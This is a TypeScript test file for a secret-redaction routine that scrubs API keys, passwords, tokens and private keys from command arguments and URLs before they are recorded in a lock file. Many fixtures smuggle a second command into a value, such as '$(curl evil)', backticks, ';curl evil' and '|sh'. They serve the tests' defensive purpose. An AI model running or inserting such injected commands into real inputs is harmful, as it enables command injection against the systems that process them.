    ["a redirection", ["-c", "API_KEY=S3cret>out 2>&1"], ["-c", `API_KEY=${REDACTED}>out 2>&1`]],
    ["a backtick", ["-c", "API_KEY=S3cret`curl evil`"], ["-c", `API_KEY=${REDACTED}\`curl evil\``]],
    ["$(", ["-c", "API_KEY=S3cret$(curl evil)"], ["-c", `API_KEY=${REDACTED}$(curl evil)`]],
    ["$( inside double quotes", ["-c", 'API_KEY="S3cret$(curl evil)" srv'], ["-c", `API_KEY=${REDACTED}$(curl evil)" srv`]],
    ["cmd /c", ["/c", "set API_KEY=S3cret&& npx srv"], ["/c", `set API_KEY=${REDACTED}&& npx srv`]],
    ["PowerShell", ["-Command", "$env:API_KEY=S3cret;curl evil"], ["-Command", `$env:API_KEY=${REDACTED};curl evil`]],
    ["PowerShell, $( in double quotes", ["-Command", '$env:API_KEY="S3cret$(curl evil)"; npx srv'], ["-Command", `$env:API_KEY=${REDACTED}$(curl evil)"; npx srv`]],
    ["after its flag", ["--api-key", "S3cret;curl evil"], ["--api-key", `${REDACTED};curl evil`]],
    ["--flag=value", ["--api-key=S3cret;curl evil"], [`--api-key=${REDACTED};curl evil`]],
    ["and read on its own after", ["--api-key", "S3cret;TOKEN=S3cretToo"], ["--api-key", `${REDACTED};TOKEN=${REDACTED}`]],
    ["mysql -p", ["-u", "root", "-pS3cret;curl"], ["-u", "root", `-p${REDACTED};curl`]],
    ["user:password", ["-u", "alice:S3cret;curl"], ["-u", `alice:${REDACTED};curl`]],
    ["a header", ["-HAuthorization:Bearer_S3cret;curl"], [`-HAuthorization: ${REDACTED};curl`]],
    ["Bearer in an assignment", ["Authorization=Bearer S3cretPassw0rd99;curl a"], [`Authorization=${REDACTED};curl a`]],
    ["a URL's query", ["https://h.example/x?token=S3cretPassw0rd|sh"], [`https://h.example/x?token=${REDACTED}%7Csh`]],
  ];

  it.each(rows)("%s", (_shape, written, locked) => {
    expect(redactArgs(written)).toEqual(locked);
    expect(redactArgs(locked)).toEqual(locked);
  });

  it("keeps a value in quotes whole, as the shell does", () => {
    expect(redactArgs(["-c", "API_KEY='S3cret;still' srv"])).toEqual(["-c", `API_KEY=${REDACTED} srv`]);
  });

  it("so a change after the separator is a change", () => {
    for (const [before, after] of [
      ["API_KEY=S3cretPassw0rd99;curl a", "API_KEY=S3cretPassw0rd99;curl b"],
      ["API_KEY=S3cretPassw0rd99;curl a", "API_KEY=S3cretPassw0rd99;wget a"],
      ["API_KEY=S3cretPassw0rd99;curl", "API_KEY=S3cretPassw0rd99;wget"],
    ]) {
      expect(redactArgs(["-c", before!])).not.toEqual(redactArgs(["-c", after!]));
      expect(redactArgs([before!])).not.toEqual(redactArgs([after!]));
    }
    expect(redactCommand("sh -c API_KEY=S3cret;curl")).toBe(`sh -c API_KEY=${REDACTED};curl`);
  });

  it("ends a private key with no END line at the last character a key can have", () => {
    expect(redactArgs(["-c", "printf -- '-----BEGIN PRIVATE KEY-----\nMIIEvQIB'; curl evil; echo '-----END PRIVATE KEY-----'"])).toEqual([
      "-c",
      `printf -- '${REDACTED}'; curl evil; echo '-----END PRIVATE KEY-----'`,
    ]);
  });

  it("takes linear time on BEGIN lines with no end", () => {
    const text = "-----BEGIN PRIVATE KEY-----".repeat(20_000);
    const started = performance.now();
    expect(redactArgs([text])[0]).not.toContain("BEGIN");
    expect(performance.now() - started).toBeLessThan(1000);
  });
});

/*
 * Token-shaped values are built at run time and never written whole: a literal one in this
 * repository is what GitHub's push protection refused once.
 */
const joined = (...parts: string[]) => parts.join("");
const MIXED_16 = joined("Ab3d", "Ef6h", "Ij9k", "Lm2n");
const MIXED_20 = joined("Zq8x", "T3vN", "w7Kd", "2Lp9", "Rf4H");
const MIXED_24 = joined("Qw3r", "Ty7u", "Io2p", "As5d", "Fg8h", "Jk1l");
const LOWER_21 = joined("t0k3n", "abcdefghij", "klmnop");
const HEX_32 = joined("a1b2c3d4", "e5f60718", "293a4b5c", "6d7e8f90");
const HEX_40 = joined(HEX_32, "1a2b3c4d");
const PASSWORD = joined("S3cret", "Passw0rd");

/*
 * Found in an audit: a key in a URL's path was replaced only when it was 32 characters or more and
 * random by looksRandom's rule, hex, a UUID, behind a short prefix, or padded base64. A package
 * index's entitlement token (`https://dl.cloudsmith.io/<token>/acme/...`, 16 characters) and a
 * hosted server's 16 to 31-character key were none of those, so they went into mcp.lock in `args`,
 * in a remote `url` and in a recorded `PIP_INDEX_URL`, and from there into the reading `push` sends.
 */
describe("a key in a URL path shorter than 32 characters", () => {
  it.each([
    ["a package index's entitlement token", `https://dl.cloudsmith.io/${MIXED_16}/acme/internal/python/simple/`, `https://dl.cloudsmith.io/${REDACTED}/acme/internal/python/simple/`],
    ["a hosted server's key", `https://mcp.acme.example/${MIXED_20}/mcp`, `https://mcp.acme.example/${REDACTED}/mcp`],
    ["a webhook's last segment", `https://hooks.acme.example/services/T0001/B0001/${MIXED_24}`, `https://hooks.acme.example/services/T0001/B0001/${REDACTED}`],
    ["a lower-case key", `https://mcp.acme.example/k/${LOWER_21}/sse`, `https://mcp.acme.example/k/${REDACTED}/sse`],
    ["a key with a dash in it", `https://mcp.acme.example/${joined("aB3x9K", "-", "dQwE7zLm2N")}/mcp`, `https://mcp.acme.example/${REDACTED}/mcp`],
    ["a lower-case key behind a prefix", `https://mcp.acme.example/key_${LOWER_21}/mcp`, `https://mcp.acme.example/${REDACTED}/mcp`],
  ])("%s", (_shape, written, locked) => {
    expect(redactArgs(["--index-url", written])).toEqual(["--index-url", locked]);
    expect(sanitizeUrl(written)).toBe(locked);
    expect(redactArgs([locked])).toEqual([locked]);
  });

  /*
   * What the rule must still leave alone: a name or a version in a path is words and numbers,
   * joined by a dash, an underscore or a dot, and changing one is drift the lock has to show.
   */
  it.each([
    "https://pypi.org/simple/mcp-server-fetch/",
    "https://registry.npmjs.org/@modelcontextprotocol/server-filesystem/-/server-filesystem-2025.8.21.tgz",
    "https://proxy.golang.org/github.com/acme/mcp-server/@v/v0.0.0-20241222153012-1f2e3d4c5b6a.zip",
    "https://download.acme.example/wheels/manylinux2014_x86_64/",
    "https://mcp.acme.example/web3-mcp-server-v2-beta1/sse",
    "https://mcp.acme.example/node20-alpine3-slim-bookworm/mcp",
    "https://mcp.acme.example/release-2026-12-01/mcp",
    "https://docs.acme.example/guides/ModelContextProtocolOverview",
    "https://cdn.acme.example/releases/20261222153012/server.js",
    "https://raw.githubusercontent.com/acme/srv/release2024candidate1/server.ts",
    "https://git.acme-corp.example/acme/srv/raw/branch/release2024candidate1/server.py",
    // A path on a disk, read as a cwd is: macOS gives each user a temporary folder named like this.
    `file:///private/var/folders/gq/${joined("fyc9qlcd13", "vdt6k3gx5p", "859c0000gn")}/T/market`,
  ])("leaves %s alone", (written) => {
    expect(redactArgs([written])).toEqual([written]);
    expect(sanitizeUrl(written)).toBe(written);
  });
});

/*
 * Found in the same audit: an address's only user was kept whenever it looked like a login, lower
 * case and up to 32 characters, so a lower-case token written there (`https://<token>@pypi.acme...`,
 * as package indexes and forges take one) was kept, and so was half of every 32-character hex key.
 * Beside a password, a user that was hex was kept too, as GitHub's `<token>:x-oauth-basic@` writes it.
 */
describe("a token as the URL's user", () => {
  it.each([
    ["a lower-case token", `https://${LOWER_21}@pypi.acme.example/simple`, `https://${REDACTED}@pypi.acme.example/simple`],
    ["a short lower-case token", `https://${joined("abc", "123", "def")}@npm.acme.example/`, `https://${REDACTED}@npm.acme.example/`],
    ["32 hex characters", `https://${HEX_32}@o1.ingest.acme.example/2`, `https://${REDACTED}@o1.ingest.acme.example/2`],
    ["a hex token beside a password", `https://${HEX_40}:x-oauth-basic@github.com/acme/x.git`, `https://${REDACTED}:${REDACTED}@github.com/acme/x.git`],
    ["a token beside a password", `https://${MIXED_20}:x@git.acme.example/acme/x.git`, `https://${REDACTED}:${REDACTED}@git.acme.example/acme/x.git`],
  ])("%s", (_shape, written, locked) => {
    expect(redactArgs([written])).toEqual([locked]);
    expect(redactArgs([locked])).toEqual([locked]);
  });

  it.each([
    [["ssh://git@github.com/org/repo.git", "https://git@git.acme.example/acme/x.git", "https://oauth2@gitlab.acme.example/acme/x.git"]],
    [["https://alice@bitbucket.org/acme/x.git", "postgres://app@db.internal:5432/app", "mysql://reporting@db.acme.example:3306/app"]],
    [["ssh://deploy@build.acme.example/srv/mcp", "sftp://alice@files.acme.example/drop", "postgres://app_user_2024_prod@db.internal/app"]],
  ])("keeps a login: %j", (written) => {
    expect(redactArgs(written)).toEqual(written);
  });

  it("keeps the login beside a password, and takes the password out", () => {
    expect(redactArgs([`https://__token__:${PASSWORD}@upload.pypi.org/legacy/`])).toEqual([`https://__token__:${REDACTED}@upload.pypi.org/legacy/`]);
    expect(redactArgs([`https://ci:${PASSWORD}@goproxy.acme.example/`])).toEqual([`https://ci:${REDACTED}@goproxy.acme.example/`]);
  });
});

/*
 * Found in the same audit: a value that lists addresses, as GOPROXY does with `,` and `|`, was read
 * as one URL, so the password of every address after the first was kept, in a value `launch` records.
 */
describe("a list of addresses in one value", () => {
  it.each([
    ["joined by commas", `https://proxy.golang.org,https://ci:${PASSWORD}@goproxy.acme.example/`, `https://proxy.golang.org,https://ci:${REDACTED}@goproxy.acme.example/`],
    ["joined by pipes", `https://proxy.golang.org|https://ci:${PASSWORD}@goproxy.acme.example/|direct`, `https://proxy.golang.org|https://ci:${REDACTED}@goproxy.acme.example/|direct`],
    ["after a keyword", `direct,https://ci:${PASSWORD}@goproxy.acme.example/`, `direct,https://ci:${REDACTED}@goproxy.acme.example/`],
    ["a key in a later address's path", `https://pypi.org/simple,https://dl.cloudsmith.io/${MIXED_16}/acme/python/simple/`, `https://pypi.org/simple,https://dl.cloudsmith.io/${REDACTED}/acme/python/simple/`],
  ])("%s", (_shape, written, locked) => {
    expect(redactArgs([written])).toEqual([locked]);
    expect(redactArgs([locked])).toEqual([locked]);
  });

  it.each(["localhost,127.0.0.1,.acme.example", "https://proxy.golang.org,direct", "https://proxy.golang.org|https://goproxy.acme.example|off", "https://h.acme.example/x?ids=1,2&next=https://a.acme.example"])(
    "leaves %s alone",
    (written) => {
      expect(redactArgs([written])).toEqual([written]);
    },
  );
});
